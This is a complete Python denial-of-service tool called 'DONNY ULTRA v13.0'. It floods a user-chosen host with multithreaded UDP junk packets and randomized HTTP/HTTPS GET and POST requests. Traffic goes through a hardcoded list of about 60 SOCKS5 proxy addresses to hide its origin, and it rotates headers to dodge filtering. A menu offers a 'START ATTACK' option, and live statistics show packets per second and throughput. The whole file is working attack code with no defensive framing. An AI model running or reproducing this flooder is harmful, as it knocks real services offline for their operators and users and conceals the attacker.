#helloMadeBySherlockMops

#!/usr/bin/env python3

import socket
import socks
import threading
import random
import time
import os
import sys
import requests
from collections import deque

RED = '\033[91m'
ENDC = '\033[0m'
BOLD = '\033[1m'
YELLOW = '\033[93m'
GREEN = '\033[92m'
CYAN = '\033[96m'

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

PROXY_LIST = [
    "123.54.197.51:23878", "123.54.197.49:22342", "123.54.197.52:21480",
    "123.54.197.52:21367", "104.219.236.127:1080", "206.123.156.199:4949",
    "123.54.197.51:20475", "123.54.197.52:21791", "123.54.197.52:22425",
    "123.54.197.52:21386", "206.123.156.204:10470", "123.54.197.16:23974",
    "206.123.156.244:12171", "206.123.156.227:5716", "206.123.156.197:4113",
    "123.54.197.52:22435", "206.123.156.197:4591", "206.123.156.222:5593",
    "206.123.156.223:6321", "123.54.197.52:21427", "123.54.197.52:21212",
    "123.54.197.52:20359", "206.123.156.205:4102", "206.123.156.228:41834",
    "206.123.156.223:4470", "206.123.156.217:4048", "206.123.156.178:4693",
    "206.123.156.207:4890", "206.123.156.199:6567", "206.123.156.227:8600",
    "206.123.156.176:8474", "206.123.156.176:5245", "123.54.197.51:21208",
    "206.123.156.225:4774", "206.123.156.178:4582", "195.19.50.79:1080",
    "206.123.156.222:9385", "206.123.156.176:9838", "206.123.156.209:4124",
    "123.54.197.51:22972", "206.123.156.219:7708", "123.54.197.51:21603",
    "123.54.197.20:20430", "206.123.156.177:4346", "123.54.197.51:23502",
    "206.123.156.232:4053", "206.123.156.200:4204", "206.123.156.193:4042",
    "206.123.156.197:4827", "123.54.197.51:23036", "206.123.156.178:6342",
    "206.123.156.210:5549", "123.54.197.52:22781", "123.54.197.51:22996",
    "123.54.197.51:22826", "206.123.156.231:10787"
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36",
]

ACCEPT_VALUES = ["text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8", "*/*"]
ACCEPT_LANGUAGES = ["ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7", "en-US,en;q=0.9"]
ACCEPT_ENCODINGS = ["gzip, deflate, br", "gzip, deflate"]
CONNECTIONS = ["keep-alive", "close"]
CACHE_CONTROLS = ["no-cache", "max-age=0"]

class ProxyManager:
    def __init__(self):
        self.proxies = PROXY_LIST.copy()
        self.lock = threading.Lock()
        self.use_proxy = True
        self.chain_mode = "random"

    def set_use_proxy(self, use):
        self.use_proxy = use

    def set_chain_mode(self, mode):
        self.chain_mode = mode

    def get_random_chain(self):
        if not self.use_proxy:
            return None
        with self.lock:
            if not self.proxies:
                return None
            if self.chain_mode == "random":
                length = random.choice([1, 2, 3])
            else:
                length = int(self.chain_mode)
            chain = []
            for _ in range(min(length, len(self.proxies))):
                chain.append(random.choice(self.proxies))
            return chain

    def get_random(self):
        if not self.use_proxy:
            return None
        with self.lock:
            return random.choice(self.proxies) if self.proxies else None

    def get_count(self):
        with self.lock:
            return len(self.proxies)

class Stats:
    def __init__(self):
        self.udp_packets = 0
        self.udp_errors = 0
        self.https_requests = 0
        self.https_errors = 0
        self.bytes = 0
        self.lock = threading.Lock()
        self.start_time = time.time()
        self.packet_history = deque(maxlen=10)
        self.udp_enabled = True
        self.https_enabled = True

    def add_udp(self, packets=1, bytes_sent=0, error=False):
        with self.lock:
            if error:
                self.udp_errors += packets
            else:
                self.udp_packets += packets
                self.bytes += bytes_sent
                self.packet_history.append((time.time(), packets))

    def add_https(self, requests=1, bytes_sent=0, error=False):
        with self.lock:
            if error:
                self.https_errors += requests
            else:
                self.https_requests += requests
                self.bytes += bytes_sent
                self.packet_history.append((time.time(), 1))

    def get_udp_error_rate(self):
        with self.lock:
            total = self.udp_packets + self.udp_errors
            return (self.udp_errors / total * 100) if total > 0 else 0

    def get_https_error_rate(self):
        with self.lock:
            total = self.https_requests + self.https_errors
            return (self.https_errors / total * 100) if total > 0 else 0

    def get_pps(self):
        with self.lock:
            if not self.packet_history:
                return 0
            now = time.time()
            total = 0
            for ts, pkts in self.packet_history:
                if now - ts <= 10:
                    total += pkts
            return int(total / 10) if total > 0 else 0

    def get_mbps(self):
        with self.lock:
            return (self.bytes * 8) / (1024 * 1024) if self.bytes > 0 else 0

    def get_mb(self):
        with self.lock:
            return self.bytes / (1024 * 1024)

    def get_gb(self):
        with self.lock:
            return self.bytes / (1024 * 1024 * 1024)

    def get_elapsed(self):
        return int(time.time() - self.start_time)

    def format_elapsed(self):
        sec = self.get_elapsed()
        return f"{sec//60:02d}:{sec%60:02d}"

class Randomizer:
    @staticmethod
    def get_user_agent():
        return random.choice(USER_AGENTS)

    @staticmethod
    def get_headers():
        return {
            "User-Agent": Randomizer.get_user_agent(),
            "Accept": random.choice(ACCEPT_VALUES),
            "Accept-Language": random.choice(ACCEPT_LANGUAGES),
            "Accept-Encoding": random.choice(ACCEPT_ENCODINGS),
            "Connection": random.choice(CONNECTIONS),
            "Cache-Control": random.choice(CACHE_CONTROLS),
        }

    @staticmethod
    def get_random_path():
        paths = ["/", "/index.html", "/api", "/home", "/search", "/blog", "/wp-admin", "/login"]
        return random.choice(paths)

    @staticmethod
    def get_random_params():
        if random.random() > 0.5:
            return f"?id={random.randint(1,99999)}"
        return ""

class SmartFlood:
    def __init__(self):
        self.proxy_manager = ProxyManager()
        self.target = "httpbin.org"
        self.port = 80
        self.https = False
        self.threads_udp = 80
        self.threads_https = 80
        self.running = False
        self.stats = Stats()
        self.randomizer = Randomizer()
        self.stats_thread_running = False

    def udp_worker(self):
        while self.running and self.stats.udp_enabled:
            try:
                if self.proxy_manager.use_proxy:
                    chain = self.proxy_manager.get_random_chain()
                    if not chain:
                        time.sleep(0.01)
                        continue
                    first = chain[0]
                    proxy_ip, proxy_port = first.split(":")
                    sock = socks.socksocket()
                    sock.set_proxy(socks.SOCKS5, proxy_ip, int(proxy_port))
                    sock.connect((self.target, self.port))
                else:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                packet_size = random.randint(4096, 8192)
                data = random._urandom(packet_size)
                if self.proxy_manager.use_proxy:
                    sock.send(data)
                    sock.close()
                else:
                    sock.sendto(data, (self.target, self.port))
                    sock.close()
                self.stats.add_udp(bytes_sent=packet_size)
                time.sleep(0.0001)
            except:
                self.stats.add_udp(error=True)
                time.sleep(0.001)

    def https_worker(self):
        session = requests.Session()
        session.verify = False
        while self.running and self.stats.https_enabled:
            try:
                protocol = "https" if self.https else "http"
                path = self.randomizer.get_random_path()
                params = self.randomizer.get_random_params()
                url = f"{protocol}://{self.target}:{self.port}{path}{params}"
                headers = self.randomizer.get_headers()
                if self.proxy_manager.use_proxy:
                    proxy = self.proxy_manager.get_random()
                    if not proxy:
                        time.sleep(0.01)
                        continue
                    proxy_url = f"socks5://{proxy}"
                    proxies = {"http": proxy_url, "https": proxy_url}
                else:
                    proxies = None
                if random.random() > 0.7:
                    session.post(url, headers=headers, data="a"*random.randint(64,256), proxies=proxies, timeout=5)
                else:
                    session.get(url, headers=headers, proxies=proxies, timeout=5)
                self.stats.add_https(bytes_sent=512)
                time.sleep(0.0005)
            except:
                self.stats.add_https(error=True)
                time.sleep(0.001)

    def auto_disabler(self):
        while self.running:
            time.sleep(5)
            udp_error = self.stats.get_udp_error_rate()
            https_error = self.stats.get_https_error_rate()
            if udp_error > 95 and self.stats.udp_enabled:
                self.stats.udp_enabled = False
            elif udp_error <= 90 and not self.stats.udp_enabled:
                self.stats.udp_enabled = True
            if https_error > 95 and self.stats.https_enabled:
                self.stats.https_enabled = False
            elif https_error <= 90 and not self.stats.https_enabled:
                self.stats.https_enabled = True

    def stats_display(self):
        while self.stats_thread_running:
            os.system("clear" if os.name == "posix" else "cls")
            pps = self.stats.get_pps()
            mbps = self.stats.get_mbps()
            mb = self.stats.get_mb()
            gb = self.stats.get_gb()
            elapsed = self.stats.format_elapsed()
            udp_error = self.stats.get_udp_error_rate()
            https_error = self.stats.get_https_error_rate()
            udp_status = f"{GREEN}ON{ENDC}" if self.stats.udp_enabled else f"{RED}OFF{ENDC}"
            https_status = f"{GREEN}ON{ENDC}" if self.stats.https_enabled else f"{RED}OFF{ENDC}"
            proxy_status = "PROXY" if self.proxy_manager.use_proxy else "DIRECT"
            chain_display = {"random":"RANDOM","1":"1","2":"2","3":"3"}.get(self.proxy_manager.chain_mode, "RANDOM")

            print(f"{BOLD}{RED}")
            print("╔════════════════════════════════════════════════════════════════════════╗")
            print("║              DONNY ULTRA v13.0 — 60 PROXIES                           ║")
            print("╚════════════════════════════════════════════════════════════════════════╝")
            print(f"{ENDC}")
            print(f"{CYAN}  TARGET: {self.target}:{self.port} {'HTTPS' if self.https else 'HTTP'} | {proxy_status}{ENDC}")
            if self.proxy_manager.use_proxy:
                print(f"  CHAIN: {chain_display} | PROXIES: {self.proxy_manager.get_count()}")
            print(f"  TIME: {elapsed} | PACKETS: {self.stats.udp_packets + self.stats.https_requests:,} | DATA: {mb:.1f} MB ({gb:.3f} GB)")
            print(f"  SPEED: {pps:,} pps | {mbps:.1f} Mbps")
            print(f"  UDP: {self.stats.udp_packets:,} pkts | ERR {self.stats.udp_errors:,} [{udp_error:.1f}%] [{udp_status}]")
            print(f"  HTTPS: {self.stats.https_requests:,} req | ERR {self.stats.https_errors:,} [{https_error:.1f}%] [{https_status}]")
            print(f"{YELLOW}  Ctrl+C — stop attack{ENDC}")
            time.sleep(1)

    def start(self):
        self.running = True
        self.stats_thread_running = True
        for _ in range(self.threads_udp):
            threading.Thread(target=self.udp_worker, daemon=True).start()
        for _ in range(self.threads_https):
            threading.Thread(target=self.https_worker, daemon=True).start()
        threading.Thread(target=self.auto_disabler, daemon=True).start()
        threading.Thread(target=self.stats_display, daemon=True).start()

    def stop(self):
        self.running = False
        self.stats_thread_running = False

class Menu:
    def __init__(self):
        self.flood = SmartFlood()
        self.running = True

    def clear(self):
        os.system("clear" if os.name == "posix" else "cls")

    def show(self):
        self.clear()
        proxy_status = "PROXY ON" if self.flood.proxy_manager.use_proxy else "PROXY OFF"
        chain_mode = {"random":"RANDOM","1":"1","2":"2","3":"3"}.get(self.flood.proxy_manager.chain_mode, "RANDOM")
        print(f"{BOLD}{RED}")
        print("╔════════════════════════════════════════════════════════════════════╗")
        print("║              DONNY ULTRA v13.0 — 60 PROXIES                       ║")
        print("╚════════════════════════════════════════════════════════════════════╝")
        print(f"{ENDC}")
        print(f"{CYAN}  CURRENT TARGET: {self.flood.target}:{self.flood.port} ({'HTTPS' if self.flood.https else 'HTTP'}){ENDC}")
        print(f"  PROXY: {proxy_status} | CHAIN: {chain_mode if self.flood.proxy_manager.use_proxy else '-'}")
        print(f"  THREADS: UDP={self.flood.threads_udp} | HTTPS={self.flood.threads_https}")
        print(f"  PROXIES AVAILABLE: {self.flood.proxy_manager.get_count()}")
        print()
        print(f"{YELLOW}  ┌────────────────────────────────────────────────────────────────┐")
        print(f"  │ 1. TARGET (IP/domain, port, protocol)                         │")
        print(f"  │ 2. PROXY (on/off, chain mode)                                 │")
        print(f"  │ 3. THREADS (UDP / HTTPS)                                      │")
        print(f"  │ 4. START ATTACK                                               │")
        print(f"  │ 5. EXIT                                                       │")
        print(f"  └────────────────────────────────────────────────────────────────┘{ENDC}")

    def set_target(self):
        self.clear()
        print(f"{CYAN}SET TARGET{ENDC}")
        target = input(f"IP/domain [{self.flood.target}]: ").strip()
        if target:
            self.flood.target = target
        port = input(f"Port [{self.flood.port}]: ").strip()
        if port:
            try:
                self.flood.port = int(port)
            except:
                pass
        proto = input(f"1 - HTTP, 2 - HTTPS [{2 if self.flood.https else 1}]: ").strip()
        if proto == "1":
            self.flood.https = False
            if self.flood.port == 443:
                self.flood.port = 80
        elif proto == "2":
            self.flood.https = True
            if self.flood.port == 80:
                self.flood.port = 443
        print(f"Target: {self.flood.target}:{self.flood.port} ({'HTTPS' if self.flood.https else 'HTTP'})")
        input("Enter to continue...")

    def set_proxy(self):
        self.clear()
        print(f"{CYAN}PROXY SETTINGS{ENDC}")
        print(f"Current: {'ON' if self.flood.proxy_manager.use_proxy else 'OFF'}")
        choice = input("1 - PROXY ON, 2 - PROXY OFF: ").strip()
        if choice == "1":
            self.flood.proxy_manager.set_use_proxy(True)
            print("Proxy mode: ON")
            chain = input("Chain mode: 1 - RANDOM (1-3), 2 - 1, 3 - 2, 4 - 3: ").strip()
            if chain == "1":
                self.flood.proxy_manager.set_chain_mode("random")
            elif chain == "2":
                self.flood.proxy_manager.set_chain_mode("1")
            elif chain == "3":
                self.flood.proxy_manager.set_chain_mode("2")
            elif chain == "4":
                self.flood.proxy_manager.set_chain_mode("3")
        elif choice == "2":
            self.flood.proxy_manager.set_use_proxy(False)
            print("Proxy mode: OFF")
        input("Enter to continue...")

    def set_threads(self):
        self.clear()
        print(f"{CYAN}THREADS{ENDC}")
        udp = input(f"UDP threads (20-200) [{self.flood.threads_udp}]: ").strip()
        if udp:
            try:
                self.flood.threads_udp = min(200, max(20, int(udp)))
            except:
                pass
        https = input(f"HTTPS threads (20-200) [{self.flood.threads_https}]: ").strip()
        if https:
            try:
                self.flood.threads_https = min(200, max(20, int(https)))
            except:
                pass
        print(f"UDP={self.flood.threads_udp} HTTPS={self.flood.threads_https}")
        input("Enter to continue...")

    def start_attack(self):
        self.clear()
        print(f"{RED}STARTING ATTACK...{ENDC}")
        print(f"Target: {self.flood.target}:{self.flood.port}")
        print(f"Proxy: {'ON' if self.flood.proxy_manager.use_proxy else 'OFF'}")
        print(f"Threads: UDP={self.flood.threads_udp} HTTPS={self.flood.threads_https}")
        input("Press Enter to begin...")
        self.flood.start()
        try:
            while self.flood.running:
                time.sleep(1)
        except KeyboardInterrupt:
            self.flood.stop()
            print(f"\n{RED}Attack stopped{ENDC}")
            time.sleep(2)

    def run(self):
        while self.running:
            self.show()
            choice = input(f"\n{RED}Choose: {ENDC}").strip()
            if choice == "1":
                self.set_target()
            elif choice == "2":
                self.set_proxy()
            elif choice == "3":
                self.set_threads()
            elif choice == "4":
                self.start_attack()
            elif choice == "5":
                self.running = False
                print("Exiting...")

if __name__ == "__main__":
    try:
        Menu().run()
    except KeyboardInterrupt:
        print("\nExiting...")
        sys.exit(0)
